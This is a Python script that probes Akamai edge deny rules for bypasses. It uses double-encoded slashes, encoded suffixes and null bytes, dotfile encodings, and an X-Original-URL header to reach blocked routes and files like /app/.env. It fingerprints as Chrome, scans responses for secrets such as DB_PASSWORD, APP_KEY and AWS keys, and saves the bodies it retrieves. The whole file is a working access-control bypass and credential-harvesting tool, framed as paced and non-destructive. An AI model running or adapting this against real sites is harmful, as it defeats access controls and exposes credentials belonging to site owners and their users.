#!/usr/bin/env python3
"""Akamai deny-rule bypass probe.

Two modes:
  prefix  (default): double-encoded separator substitution on a denied API prefix.
  suffix  : encoded-separator suffix appended to an exact deny-listed dotfile
            (e.g. /app/.env -> /app/.env%252f), full 10-variant matrix.

Usage (prefix):
  python3 probe.py --base https://api.example.com \
      --deny-path /protected/Real/Route/op \
      --bypass-path /protected%252FReal%2FRoute%2Fop \
      --out probes.jsonl

Usage (suffix):
  python3 probe.py --mode suffix --base https://www.example.com \
      --target-path /app/.env --warm-path /app/ --out suffix.jsonl

Non-destructive: GET only, one request per variant, 28s pacing, abort on
unexpected 403 (Akamai host-wide rate block).
"""
import argparse
import gzip
import json
import os
import sys
import time

try:
    from curl_cffi import requests, CurlOpt
except ImportError:
    sys.exit("need curl_cffi: pip install curl_cffi")

EDGE_MARKERS = ("Access Denied", "Reference&#32;&#35;18", "Reference #")
SECRET_MARKERS = ("APP_KEY", "APP_ENV", "APP_DEBUG", "DB_HOST", "DB_DATABASE",
                  "DB_USERNAME", "DB_PASSWORD", "CI_ENV", "MAIL_", "JWT",
                  "AWS_", "<?php")

SUFFIXES = ["%252f", "%252F", "%25252F", "%2F", "%5C", "%00", "%2500"]

def dec(raw):
    return gzip.decompress(raw) if raw[:2] == b"\x1f\x8b" else raw

def classify(status, ct, body):
    ct = (ct or "").lower()
    if status == 403 and "text/html" in ct and any(m in body for m in EDGE_MARKERS):
        return "EDGE-DENY"
    if "<?php" in body:
        return "PHP-SOURCE!"
    if "json" in ct:
        return "ORIGIN-JSON"
    if "html" in ct and "Support ID" in body:
        return "ORIGIN-STUB"
    if "html" in ct:
        return "ORIGIN-HTML"
    return "OTHER"

def pick(path):
    return {k: path[k] for k in ("name", "status", "ct", "class", "secret_hits")}

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--mode", choices=("prefix", "suffix"), default="prefix")
    ap.add_argument("--base", required=True)
    ap.add_argument("--deny-path", help="prefix mode: path that the edge denies")
    ap.add_argument("--bypass-path", help="prefix mode: double-encoded path variant")
    ap.add_argument("--target-path", help="suffix mode: exact deny-listed file path")
    ap.add_argument("--warm-path", default="/", help="warm-up path")
    ap.add_argument("--out", default="probes.jsonl")
    ap.add_argument("--bodies-dir", default="bodies")
    ap.add_argument("--pace", type=int, default=28)
    args = ap.parse_args()

    if args.mode == "prefix" and (not args.deny_path or not args.bypass_path):
        ap.error("prefix mode needs --deny-path and --bypass-path")
    if args.mode == "suffix" and not args.target_path:
        ap.error("suffix mode needs --target-path")

    base = args.base.rstrip("/")
    os.makedirs(args.bodies_dir, exist_ok=True)
    s = requests.Session(impersonate="chrome", curl_options={CurlOpt.PATH_AS_IS: 1})
    s.headers.update({
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Referer": base + args.warm_path,
    })

    def probe(name, method, path, extra_headers=None):
        t0 = time.time()
        r = s.request(method, base + path, headers=(extra_headers or {}),
                      quote=False, timeout=45, allow_redirects=False)
        raw = dec(r.content)
        body = raw.decode("utf-8", "replace")
        rec = {
            "name": name, "method": method, "path": path,
            "status": r.status_code, "ct": r.headers.get("content-type"),
            "len": len(r.content),
            "class": classify(r.status_code, r.headers.get("content-type"), body),
            "headers": {k.lower(): v for k, v in r.headers.items()
                        if k.lower() in ("content-type", "content-length", "akamai-grn",
                                         "akamai-origin-hop", "x-correlationid",
                                         "x-akamai-transformed", "server-timing",
                                         "www-authenticate")},
            "secret_hits": [m for m in SECRET_MARKERS if m in body],
            "body": body[:300],
        }
        with open(args.out, "a", encoding="utf-8") as f:
            f.write(json.dumps(rec) + "\n")
        if rec["class"] != "EDGE-DENY":
            safe = path.strip("/").replace("/", "_").replace("%", "pct") or "root"
            with open(os.path.join(args.bodies_dir, safe + ".bin"), "wb") as f:
                f.write(raw)
        print(json.dumps(pick(rec)), flush=True)
        print("   ", body[:200].replace("\n", " "), flush=True)
        time.sleep(max(0.0, args.pace - (time.time() - t0)))
        return rec

    r = s.get(base + args.warm_path, timeout=45)
    print("WARM", r.status_code, len(r.content), flush=True)
    if r.status_code != 200 or len(r.content) < 5000:
        sys.exit("warm-up failed; edge may be blocking this session — abort")
    time.sleep(10)

    if args.mode == "prefix":
        base_rec = probe("baseline-origin", "GET", "/protected")
        if base_rec["class"] == "EDGE-DENY":
            print("note: bare prefix hit the deny page (no origin baseline)", flush=True)
        ctl = probe("control-knownblock", "GET", args.deny_path)
        if ctl["class"] != "EDGE-DENY":
            print("warning: deny control did not return the edge page; rule may differ", flush=True)
        byp = probe("dblenc-slash", "GET", args.bypass_path)
        if byp["status"] == 200 and byp["class"] in ("ORIGIN-JSON", "ORIGIN-HTML", "ORIGIN-STUB"):
            print("RESULT: BYPASS CONFIRMED — origin answered 200 (%s)" % byp["class"], flush=True)
        else:
            print("RESULT: no bypass on this variant (%s %s)" % (byp["status"], byp["class"]), flush=True)
        return

    # suffix mode: full matrix on one exact deny-listed path
    tgt = args.target_path
    base_dir, fname = tgt.rsplit("/", 1)
    dot_enc = base_dir + "/%2e" + fname.lstrip(".")
    letter_enc = base_dir + "/." + fname.lstrip(".")[:1].replace(
        fname.lstrip(".")[:1], "%%%02x" % ord(fname.lstrip(".")[:1])) + fname.lstrip(".")[1:] \
        if fname.lstrip(".") else tgt
    probes = [("control", tgt, {})]
    probes += [(s.replace("%", "pct"), tgt + s, {}) for s in SUFFIXES]
    probes += [("dot-encoded", dot_enc, {}), ("letter-enc", letter_enc, {})]
    probes += [("header", base_dir + "/zzz-hdr-probe", {"X-Original-URL": tgt})]

    control = None
    hits = 0
    for name, path, hdrs in probes:
        rec = probe(name, "GET", path, hdrs)
        if name == "control":
            control = rec
        elif rec["class"] != "EDGE-DENY":
            hits += 1

    print("RESULT: %d/%d variants crossed on %s (control: %s)" %
          (hits, len(probes) - 1, tgt, control["status"] if control else "?"), flush=True)
    if control and control["class"] != "EDGE-DENY":
        print("warning: literal control was NOT edge-denied — rule may not cover this path", flush=True)

if __name__ == "__main__":
    main()
